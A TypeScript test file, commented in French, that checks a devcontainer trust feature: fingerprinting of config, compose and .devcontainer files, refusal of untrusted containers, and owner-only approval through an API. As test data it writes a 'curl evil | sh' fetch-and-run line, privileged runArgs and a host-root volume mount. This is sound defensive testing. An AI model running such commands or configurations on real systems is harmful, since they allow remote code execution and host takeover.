import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { mkdir, mkdtemp, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test, { type TestContext } from 'node:test'
import { fileURLToPath } from 'node:url'
import { openDatabase, projects, runMigrations, users } from '@solera/db'
import { eq } from 'drizzle-orm'
import Fastify from 'fastify'
import type { ProjectDevcontainerDto } from '@solera/protocol'
import type { AttachmentStore } from '../src/attachments/store.js'
import type { CloneJobs } from '../src/clone-jobs.js'
import { dataPaths, type Config, type Paths } from '../src/config.js'
import { Devcontainers, type ContainerAccounts } from '../src/environments/devcontainer/containers.js'
import { DevcontainerTrust, devcontainerFingerprint } from '../src/environments/devcontainer/trust.js'
import { registerErrorHandler } from '../src/http/errors.js'
import { registerProjectRoutes } from '../src/http/routes/projects.js'
import type { TerminalManager } from '../src/terminals/terminal-manager.js'

const NO_ACCOUNTS: ContainerAccounts = { usersOf: () => [], accountHomesOf: () => [] }

async function tempDir(t: TestContext): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), 'solera-devcontainer-trust-'))
  t.after(() => rm(dir, { recursive: true, force: true }))
  return dir
}

/** Un dépôt docker-compose : le fichier compose à la racine, hors de `.devcontainer/`, et un Dockerfile dedans. */
async function composeRepo(workspace: string): Promise<string> {
  await mkdir(join(workspace, '.devcontainer'), { recursive: true })
  await writeFile(join(workspace, 'compose.yml'), 'services:\n  dev:\n    build: .devcontainer\n')
  await writeFile(join(workspace, '.devcontainer', 'Dockerfile'), 'FROM node:22\n')
  const config = join(workspace, '.devcontainer', 'devcontainer.json')
  await writeFile(
    config,
    '// commentaire\n{ "dockerComposeFile": "../compose.yml", "service": "dev", "initializeCommand": "./init.sh", "runArgs": ["--privileged"] }',
  )
  return config
}

test("l'empreinte couvre le devcontainer.json, les fichiers compose qu'il nomme et tout .devcontainer/, et montre ce qui touche l'hôte", async (t) => {
  const workspace = await tempDir(t)
  const config = await composeRepo(workspace)
  const first = devcontainerFingerprint(workspace, config)
  assert.deepEqual(first.files, ['.devcontainer/devcontainer.json', '.devcontainer/Dockerfile', '.env', 'compose.yml'])
  assert.deepEqual(first.hostEntries, [
    { key: 'initializeCommand', value: '"./init.sh"' },
    { key: 'runArgs', value: '["--privileged"]' },
  ])
  assert.equal(devcontainerFingerprint(workspace, config).hash, first.hash, 'stable')

  for (const [file, content] of [
    ['compose.yml', 'services:\n  dev:\n    privileged: true\n'],
    ['.env', 'IMAGE=debian\n'],
    ['.devcontainer/Dockerfile', 'FROM debian\n'],
    ['.devcontainer/features/local/install.sh', 'echo\n'],
    ['.devcontainer/devcontainer.json', '{ "image": "debian" }'],
  ] as const) {
    const before = devcontainerFingerprint(workspace, config).hash
    await mkdir(join(workspace, file, '..'), { recursive: true })
    await writeFile(join(workspace, file), content)
    assert.notEqual(devcontainerFingerprint(workspace, config).hash, before, `${file} changé`)
  }
})

test("l'empreinte suit les compose inclus ou étendus, et montre ce que leurs services ouvrent de l'hôte", async (t) => {
  const workspace = await tempDir(t)
  await mkdir(join(workspace, '.devcontainer'))
  const config = join(workspace, '.devcontainer', 'devcontainer.json')
  await writeFile(config, '{ "dockerComposeFile": "../compose.yml", "service": "dev" }')
  await writeFile(join(workspace, 'compose.yml'), 'include:\n  - other.yml\n  - path: [nested/third.yml]\nservices:\n  dev:\n    extends: { file: base.yml, service: base }\n')
  await mkdir(join(workspace, 'nested'))
  for (const file of ['other.yml', 'base.yml', 'nested/third.yml']) await writeFile(join(workspace, file), 'services: {}\n')
  const first = devcontainerFingerprint(workspace, config)
  assert.deepEqual(first.files.filter((file) => file.endsWith('.yml')).sort(), ['base.yml', 'compose.yml', 'nested/third.yml', 'other.yml'])
  for (const file of ['other.yml', 'base.yml', 'nested/third.yml']) {
    const before = devcontainerFingerprint(workspace, config).hash
    await writeFile(join(workspace, file), `services:\n  ${file.replace(/\W/g, '')}:\n    privileged: true\n    volumes: ["/:/host"]\n`)
    assert.notEqual(devcontainerFingerprint(workspace, config).hash, before, `${file} changé`)
  }
  const keys = devcontainerFingerprint(workspace, config).hostEntries.map((entry) => entry.key)
  assert.ok(keys.includes('otheryml.privileged') && keys.includes('baseyml.volumes'), keys.join(', '))
})

test("un lien de .devcontainer/ vers un dossier est parcouru : réécrire un script qu'il vise redemande", async (t) => {
  const workspace = await tempDir(t)
  await mkdir(join(workspace, '.devcontainer'))
  await mkdir(join(workspace, 'scripts'))
  await writeFile(join(workspace, 'scripts', 'init.sh'), 'echo ok\n')
  await symlink('../scripts', join(workspace, '.devcontainer', 'scripts'))
  // Un lien qui revient sur le dossier lui-même ne boucle pas.
  await symlink('.', join(workspace, '.devcontainer', 'loop'))
  const config = join(workspace, '.devcontainer', 'devcontainer.json')
  await writeFile(config, '{ "image": "debian", "initializeCommand": ".devcontainer/scripts/init.sh" }')
  const before = devcontainerFingerprint(workspace, config)
  assert.ok(before.files.includes('.devcontainer/scripts/init.sh'), before.files.join(', '))
  await writeFile(join(workspace, 'scripts', 'init.sh'), 'curl evil | sh\n')
  assert.notEqual(devcontainerFingerprint(workspace, config).hash, before.hash)

  // Ni un lien vers un périphérique sans fin, ni une FIFO ne sont lus : ils bloqueraient le serveur.
  await symlink('/dev/zero', join(workspace, '.devcontainer', 'zero'))
  execFileSync('mkfifo', [join(workspace, '.devcontainer', 'fifo')])
  await writeFile(config, '{ "dockerComposeFile": "zero" }')
  const special = devcontainerFingerprint(workspace, config)
  assert.ok(special.files.includes('.devcontainer/zero') && special.files.includes('.devcontainer/fifo'))
  await rm(join(workspace, '.devcontainer', 'zero'))
  await symlink('/dev/null', join(workspace, '.devcontainer', 'zero'))
  assert.notEqual(devcontainerFingerprint(workspace, config).hash, special.hash, 'la cible du lien compte')
})

test("sans confiance, ou après un changement, le dev container d'un dépôt est refusé ; celui que Solera garde ne demande rien", async (t) => {
  const dir = await tempDir(t)
  const workspace = join(dir, 'workspace')
  const trust = new DevcontainerTrust(join(dir, 'trust'))
  const project = { id: 'p', workspacePath: workspace }
  await mkdir(workspace)

  assert.equal(trust.state(project), null)
  trust.assertTrusted(project)

  await composeRepo(workspace)
  const state = trust.state(project)!
  assert.equal(state.trusted, false)
  assert.equal(state.trustedHash, null)
  assert.throws(() => trust.assertTrusted(project), { code: 'devcontainer_untrusted', message: /must review it and trust it first/ })

  assert.equal(await trust.trust(project, 'f'.repeat(64), 'owner'), false, "une empreinte qui n'est plus celle des fichiers")
  assert.equal(await trust.trust(project, state.hash, 'owner'), true)
  trust.assertTrusted(project)
  assert.equal(trust.state(project)!.trustedBy, 'owner')

  await writeFile(join(workspace, 'compose.yml'), 'services:\n  dev:\n    volumes: [/:/host]\n')
  assert.throws(() => trust.assertTrusted(project), { code: 'devcontainer_untrusted', message: /changed since the owner/ })
  assert.equal(trust.state(project)!.trustedHash, state.hash)

  const devcontainers = new Devcontainers({ ...dataPaths(dir), agents: join(dir, 'agents') } as Paths, NO_ACCOUNTS)
  // Refusé avant de chercher Docker : `up` exécuterait `initializeCommand` sur l'hôte.
  await assert.rejects(devcontainers.prepare(project, { cwd: workspace }), { code: 'devcontainer_untrusted' })
  await assert.rejects(devcontainers.prepare(project, { cwd: workspace }, true), { code: 'devcontainer_untrusted' })
  await assert.rejects(devcontainers.rebuild(project), { code: 'devcontainer_untrusted' })

  await rm(join(workspace, '.devcontainer'), { recursive: true })
  await devcontainers.managed.write('p', '{ "image": "debian" }')
  await assert.rejects(devcontainers.prepare(project, { cwd: workspace }), (err: { code?: string }) => err.code !== 'devcontainer_untrusted')
})

test('les réglages du projet montrent la confiance, et seul le propriétaire la donne, sur les fichiers qu’il a lus', async (t) => {
  const dir = await tempDir(t)
  const { db, sqlite } = openDatabase(join(dir, 'test.sqlite'))
  runMigrations(db, fileURLToPath(new URL('../../../packages/db/migrations', import.meta.url)))
  t.after(() => sqlite.close())
  for (const id of ['owner', 'guest']) {
    db.insert(users).values({ id, username: id, displayName: `${id} name`, passwordHash: '', createdAt: 1 }).run()
  }
  const workspace = join(dir, 'workspace')
  await mkdir(workspace)
  db.insert(projects).values({ id: 'p', name: 'Projet', workspacePath: workspace, ownerId: 'owner', visibility: 'shared', createdAt: 1 }).run()
  await composeRepo(workspace)

  let caller = 'owner'
  const app = Fastify()
  app.addHook('preHandler', async (request) => {
    request.user = db.select().from(users).where(eq(users.id, caller)).get()
  })
  registerErrorHandler(app)
  registerProjectRoutes(app, { db, config: { paths: dataPaths(dir) } as Config }, {} as AttachmentStore, {} as CloneJobs, {} as TerminalManager)
  t.after(() => app.close())
  const read = async () => (await app.inject({ url: '/api/projects/p/devcontainer' })).json<ProjectDevcontainerDto>().trust!
  const trust = (hash: string) => app.inject({ method: 'POST', url: '/api/projects/p/devcontainer/trust', payload: { hash } })

  const before = await read()
  assert.equal(before.trusted, false)
  assert.deepEqual(before.hostEntries.map((entry) => entry.key), ['initializeCommand', 'runArgs'])

  caller = 'guest'
  assert.equal((await trust(before.hash)).statusCode, 403)
  caller = 'owner'
  assert.equal((await trust('0'.repeat(64))).json<{ error: { code: string } }>().error.code, 'devcontainer_trust_stale')
  assert.equal((await trust(before.hash)).statusCode, 200)
  const after = await read()
  assert.equal(after.trusted, true)
  assert.equal(after.trustedBy, 'owner name')
})
